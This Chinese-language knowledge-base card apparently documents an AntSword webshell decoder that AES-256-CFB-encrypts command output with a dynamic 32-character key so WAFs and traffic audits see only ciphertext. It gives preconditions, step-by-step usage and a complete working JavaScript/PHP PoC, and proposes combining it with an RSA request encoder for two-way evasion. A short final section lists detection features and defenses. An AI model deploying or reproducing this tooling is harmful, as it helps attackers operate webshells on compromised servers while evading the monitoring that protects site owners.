---
id: web-php-rce-webshell-aes-cfb-dynamic-key-response-encoder
title: 蚁剑返回包 AES-256-CFB 动态密钥解码器：asoutput 注入 asenc 加密回显，decode_str/decode_buff 客户端解密，响应流量只见密文
type: scenario
domain: web
path: web/php/rce
technique: antsword-aes-256-cfb-dynamic-key-response-decoder
tags:
- php
- webshell
- antsword
- traffic-evasion
- aes
- waf-bypass
- response-encryption
- openssl
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1246
  verified_at: '2026-12-14T12:25:14+08:00'
  notes: 已对照原文 content.md 0x5 节 aes-256-cfb(zeroPadding) 解码器代码与图14核对：asoutput 注入 asenc（base64_encode($out)→openssl_encrypt AES-256-CFB、OPENSSL_RAW_DATA|OPENSSL_ZERO_PADDING、iv=$key→外层 base64）、randomRange(32,32) 生成 32 位 key 并内联 shell 与客户端两侧、decryptText 用 Buffer.alloc(32,'a')+buff.write 补/截 32 字节、CryptoJS AES.decrypt mode:CFB+padding:ZeroPadding、decode_str/decode_buff 解密后再 base64 还原，均与原文一致；图14 响应体为 base64 密文（Content-Length 475），与解码器生效后的加密回显一致。修正一处坏链：[[web-php-rce-webshell-no-param-get-defined-vars]]→[[web-php-rce-no-param-get-defined-vars]]（KB 与 staging 同步）。dedup 复核 recommendation=new，与请求侧 rsa-traffic-encoder / random-cookie-dynamic-key-xor-encoder 方向不同、非同链。原文未标注受影响版本，无 CVE；未复现。
url: /docs/web/php/rce/web-php-rce-webshell-aes-cfb-dynamic-key-response-encoder/
draft: false
kb_aliases:
- 蚁剑解码器返回包加密
- asoutput asenc 返回包加密
- decode_str decode_buff 自定义解码器
- AES-256-CFB 零填充流量免杀
- 动态 32 位密钥解码器
- 响应侧流量加密
---

## 一句话结论

蚁剑（AntSword）自定义解码器的 `asoutput()` 返回一段 PHP `asenc($out)` 函数定义，蚁剑会把这段定义注入每个请求、由 shell 在输出前调用：先 `base64_encode($out)`，再用随机生成的 32 位 key 做 `openssl_encrypt(..., "AES-256-CFB", $key, OPENSSL_RAW_DATA|OPENSSL_ZERO_PADDING, $iv=$key)` 并再次 base64；客户端 `decode_str`/`decode_buff` 用 CryptoJS 以同 key/iv/mode 解密再 base64 解码。请求侧用 RSA 编码器、响应侧用该解码器后，两个方向的流量都是密文，只检测响应明文的 WAF/流量审计全部失效。

## 原理

- **蚁剑解码器接口**：`module.exports` 提供 `asoutput`（返回注入到 shell 的编码函数定义，函数名必须是 `asenc`，语法与 shell 语言一致）与 `decode_str`/`decode_buff`（客户端对返回数据解码）。请求时蚁剑把 `asoutput()` 的字符串拼进 payload，shell 执行到输出环节时调用 `asenc` 把结果加密后再回显。
- **shell 端加密**：`asenc($out)` 中 `$key` 由解码器 `randomRange(32,32)` 随机生成（大小写字母+数字 32 位）并直接内联进函数体，`$iv=$key`；`openssl_encrypt(base64_encode($out), "AES-256-CFB", $key, OPENSSL_RAW_DATA|OPENSSL_ZERO_PADDING, $iv)` 输出原始密文，外层再 `base64_encode` 便于传输。先对明文 base64 是为了规避二进制/中文在加密与传输层的编码问题。
- **客户端解密**：`decryptText` 用 `Buffer.alloc(32,'a')` + `buff.write(keyStr,0)` 把 key 补/截到 32 字节（32 位 key 时补位不生效，短 key 则以 `a` 补齐），CryptoJS `AES.decrypt` 以 `mode: CFB`、`padding: ZeroPadding`、`iv = key` 解密；`decode_str` 解密后再 `Buffer.from(ret,'base64')` 还原原文，`decode_buff` 对二进制（文件下载等）同样处理。
- **为什么能过 WAF**：响应体是 base64 的 AES 密文，不含命令输出、路径、文件内容等任何明文特征；请求体侧再配合 RSA 编码器（公钥解密 shell），WAF 双向都只能看到随机串。零填充（ZeroPadding）使密文长度与明文对齐，CFB 是流模式，两端实现必须严格一致（PHP 的 `OPENSSL_RAW_DATA|OPENSSL_ZERO_PADDING` 对应 CryptoJS 的 CFB+ZeroPadding）。
- **边界**：依赖 PHP openssl 扩展与客户端 crypto-js；对 hook eval/openssl_encrypt 的 RASP、基于行为/机器学习的检测无效；注入的 `function asenc(...)` 定义本身留在请求体里，仍是可写的静态特征。

## 触发条件

- 蚁剑 v2.x 支持自定义解码器（模块目录可写），目标 shell 为 PHP 且启用 openssl 扩展。
- 客户端 `AS_WORKDIR` 下安装有 crypto-js（`npm install crypto-js`）。
- 攻击者能新建/编辑解码器并让连接使用它；如需双向加密，请求侧另配 RSA 编码器与对应公钥 shell。
- 目标 WAF/审计以明文特征匹配为主，未对请求体中的 PHP 函数定义做规则。

## 利用步骤

1. 在蚁剑「解码器」中新建 php 解码器，粘贴下述代码（`randomRange(32,32)` 每次加载生成新 key）。
2. `asoutput()` 返回 `asenc` 定义：`base64_encode` → `openssl_encrypt` AES-256-CFB 零填充（iv=key）→ 外层 `base64_encode`。
3. `decode_str`/`decode_buff` 用 CryptoJS 以相同 key/iv/mode 解密，再 base64 解码还原。
4. 连接 shell 后，每次请求蚁剑自动注入 `asenc`，命令回显、文件内容等全部以密文返回；配合 RSA 编码器时请求体也是 RSA 密文。
5. 抓包验证：响应体为高熵 base64，本地蚁剑正常显示明文结果。

## PoC

```javascript
'use strict';
const path = require('path');
var CryptoJS = require(path.join(window.antSword.remote.process.env.AS_WORKDIR, 'node_modules/crypto-js'));

function randomRange(min, max){
    var returnStr = "", range = (max ? Math.round(Math.random() * (max-min)) + min : min),
        charStr = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
    for(var i=0; i<range; i++){
        var index = Math.round(Math.random() * (charStr.length-1));
        returnStr += charStr.substring(index,index+1);
    }
    return returnStr;
}
var key = randomRange(32,32);   // 动态 32 位 key，内联进 shell 与客户端

function decryptText(keyStr, text) {
  let buff = Buffer.alloc(32, 'a');
  buff.write(keyStr,0);
  keyStr = buff.toString();
  return CryptoJS.AES.decrypt(text, CryptoJS.enc.Utf8.parse(keyStr), {
    iv: CryptoJS.enc.Utf8.parse(keyStr),
    mode: CryptoJS.mode.CFB,
    padding: CryptoJS.pad.ZeroPadding
  }).toString(CryptoJS.enc.Utf8);
}

module.exports = {
  asoutput: () => {
    return `function asenc($out){
      $key=${key};
      $iv=$key;
      return @base64_encode(openssl_encrypt(base64_encode($out), "AES-256-CFB", $key,OPENSSL_RAW_DATA|OPENSSL_ZERO_PADDING, $iv));
    }`.replace(/\n\s+/g, '');
  },
  decode_str: (data, ext={}) => {
    if(data.length === 0) { return data; }
    return Buffer.from(decryptText(key, data), 'base64').toString();
  },
  decode_buff: (data, ext={}) => {
    if(data.length === 0) { return data; }
    return Buffer.from(decryptText(key, Buffer.from(data).toString()), 'base64');
  }
}
```

## 变体与关联

- 变体：同机制可换成 XOR 动态密钥（base64→逐字节 XOR→base64，`asenc` 与 `decode_buff` 对称实现），作者在文中给出的 XOR 版本未调通，思路一致。
- 关联：[[web-php-rce-webshell-rsa-traffic-encoder]]（请求侧 RSA 编码器，公钥解密 shell，可与本卡组合成双向加密）；[[web-php-rce-webshell-random-cookie-dynamic-key-xor-encoder]]（请求侧随机 Cookie 动态密钥编码器）；[[web-php-rce-no-param-get-defined-vars]]（同篇的无参数 shell 变体，`reset(get_defined_vars()[@_POST])` 取密码）。
- 边界：CFB+ZeroPadding 两端参数必须逐项对齐（`OPENSSL_RAW_DATA|OPENSSL_ZERO_PADDING` vs CryptoJS CFB/ZeroPadding），任何一侧默认填充都会解密失败；key 短于 32 字节时两端补 `a` 的规则要一致。

## 检测与防御

- 流量检测：响应体大块高熵 base64、同一会话内请求/响应无明显明文对应关系；请求体中出现 `function asenc(`、`openssl_encrypt(`、`base64_encode($out)` 等注入片段（`asenc` 定义随每个请求出现，是稳定特征）。
- 主机检测：hook/审计 `openssl_encrypt` 与 `eval` 的相邻调用、PHP 进程加载非系统扩展行为；文件完整性监控新增/变更 PHP 文件。
- WAF 规则：对请求体中的 PHP 函数定义、`get_defined_vars`、`openssl_public_decrypt` 等组合做拦截；单纯内容加密无法绕过语义级检测。
- 防御定位：流量加密只对抗明文特征匹配，对 RASP、行为与 ML 检测无效；核心仍是禁止 webshell 落地与 eval 执行。
